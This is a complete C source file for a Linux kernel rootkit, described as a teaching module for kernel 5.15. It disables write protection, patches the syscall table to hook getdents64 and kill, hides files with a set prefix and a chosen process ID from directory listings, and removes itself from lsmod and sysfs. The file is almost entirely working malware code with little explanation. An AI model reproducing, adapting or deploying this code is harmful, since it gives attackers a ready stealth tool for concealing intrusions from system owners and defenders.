// SPDX-License-Identifier: GPL-2.0
/*
 * rootkit.c - minimal teaching rootkit
 * Target: Linux Mint 21.3 "Virginia" (Ubuntu 22.04 base, kernel 5.15, x86_64)
 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/kprobes.h>
#include <linux/syscalls.h>
#include <linux/dirent.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/file.h>
#include <linux/fdtable.h>
#include <linux/magic.h>
#include <linux/sched.h>
#include <linux/sched/signal.h>
#include <linux/string.h>
#include <asm/special_insns.h>
#include <asm/processor-flags.h>
#include <asm/unistd.h>

#define HIDE_PREFIX "rootkit_"
#define MAGIC_SIG   63

static bool hide_self = true;
module_param(hide_self, bool, 0444);
MODULE_PARM_DESC(hide_self, "Remove this module from lsmod (default 1)");

static unsigned long *sys_call_table = NULL;
static unsigned long (*kallsyms_lookup_name_fn)(const char *) = NULL;

static asmlinkage long (*orig_getdents64)(const struct pt_regs *regs);
static asmlinkage long (*orig_kill)(const struct pt_regs *regs);

static char hidden_pid[16] = {0};

static inline void wp_off(void) { native_write_cr0(native_read_cr0() & ~X86_CR0_WP); }
static inline void wp_on(void)  { native_write_cr0(native_read_cr0() |  X86_CR0_WP); }

static int kp_pre(struct kprobe *p, struct pt_regs *regs) { return 0; }
static void kp_post(struct kprobe *p, struct pt_regs *regs, unsigned long flags) { }

static unsigned long resolve_kallsyms_lookup_name(void)
{
	struct kprobe kp = {
		.symbol_name  = "kallsyms_lookup_name",
		.pre_handler  = kp_pre,
		.post_handler = kp_post,
	};
	unsigned long addr;

	if (register_kprobe(&kp) < 0)
		return 0;

	addr = (unsigned long)kp.addr;
	unregister_kprobe(&kp);
	return addr;
}

static bool is_proc_dir(unsigned long fd)
{
	struct fd f = fdget(fd);
	bool ret = false;

	if (f.file && f.file->f_path.dentry)
		ret = (f.file->f_path.dentry->d_sb->s_magic == PROC_SUPER_MAGIC);

	fdput(f);
	return ret;
}

static bool should_hide(const char *name, bool in_proc)
{
	if (strncmp(name, HIDE_PREFIX, sizeof(HIDE_PREFIX) - 1) == 0)
		return true;

	if (in_proc && hidden_pid[0] && strcmp(name, hidden_pid) == 0)
		return true;

	return false;
}

static asmlinkage long hook_getdents64(const struct pt_regs *regs)
{
	unsigned long fd   = regs->di;
	unsigned long ubuf = regs->si;

	struct linux_dirent64 *kbuf, *cur, *prev = NULL;
	unsigned long offset = 0;
	bool in_proc;
	long ret;

	ret = orig_getdents64(regs);
	if (ret <= 0)
		return ret;

	kbuf = kzalloc(ret, GFP_KERNEL);
	if (!kbuf)
		return ret;

	if (copy_from_user(kbuf, (void __user *)ubuf, ret)) {
		kfree(kbuf);
		return ret;
	}

	in_proc = is_proc_dir(fd);

	while (offset < ret) {
		cur = (struct linux_dirent64 *)((char *)kbuf + offset);

		if (should_hide(cur->d_name, in_proc)) {
			if (cur == kbuf) {
				ret -= cur->d_reclen;
				memmove(cur, (char *)cur + cur->d_reclen, ret);
				continue;
			}
			prev->d_reclen += cur->d_reclen;
		} else {
			prev = cur;
		}

		offset += cur->d_reclen;
	}

	if (copy_to_user((void __user *)ubuf, kbuf, ret)) {
		kfree(kbuf);
		return ret;
	}

	kfree(kbuf);
	return ret;
}

static asmlinkage long hook_kill(const struct pt_regs *regs)
{
	pid_t pid = (pid_t)regs->di;
	int   sig = (int)regs->si;
	char  buf[16];

	if (sig != MAGIC_SIG)
		return orig_kill(regs);

	snprintf(buf, sizeof(buf), "%d", pid);

	if (hidden_pid[0] && strcmp(buf, hidden_pid) == 0) {
		hidden_pid[0] = '\0';
		pr_info("rootkit: PID %d unhidden\n", pid);
	} else {
		strscpy(hidden_pid, buf, sizeof(hidden_pid));
		pr_info("rootkit: PID %d hidden\n", pid);
	}

	return 0;
}

static int __init rk_init(void)
{
	unsigned long kln, real_getdents64;

	kln = resolve_kallsyms_lookup_name();
	if (!kln) {
		pr_err("rootkit: kallsyms_lookup_name not resolvable\n");
		return -EINVAL;
	}
	kallsyms_lookup_name_fn = (void *)kln;

	sys_call_table = (unsigned long *)kallsyms_lookup_name_fn("sys_call_table");
	if (!sys_call_table) {
		pr_err("rootkit: sys_call_table not found\n");
		return -EINVAL;
	}

	/* Sanity check via kallsyms: the table must already point at the real
	 * __x64_sys_getdents64 wrapper, otherwise we found garbage. */
	real_getdents64 = kallsyms_lookup_name_fn("__x64_sys_getdents64");
	if (!real_getdents64 ||
	    sys_call_table[__NR_getdents64] != real_getdents64) {
		pr_err("rootkit: sys_call_table sanity check failed\n");
		return -EINVAL;
	}

	orig_getdents64 = (void *)sys_call_table[__NR_getdents64];
	orig_kill       = (void *)sys_call_table[__NR_kill];

	wp_off();
	sys_call_table[__NR_getdents64] = (unsigned long)hook_getdents64;
	sys_call_table[__NR_kill]       = (unsigned long)hook_kill;
	wp_on();

	if (hide_self) {
		list_del_init(&THIS_MODULE->list);
		kobject_del(&THIS_MODULE->mkobj.kobj);
	}

	pr_info("rootkit: loaded (hide_self=%d)\n", hide_self);
	return 0;
}

static void __exit rk_exit(void)
{
	if (sys_call_table) {
		wp_off();
		sys_call_table[__NR_getdents64] = (unsigned long)orig_getdents64;
		sys_call_table[__NR_kill]       = (unsigned long)orig_kill;
		wp_on();
	}
	pr_info("rootkit: unloaded\n");
}

module_init(rk_init);
module_exit(rk_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("your name");
MODULE_DESCRIPTION("Minimal teaching rootkit: getdents64/kill hooks");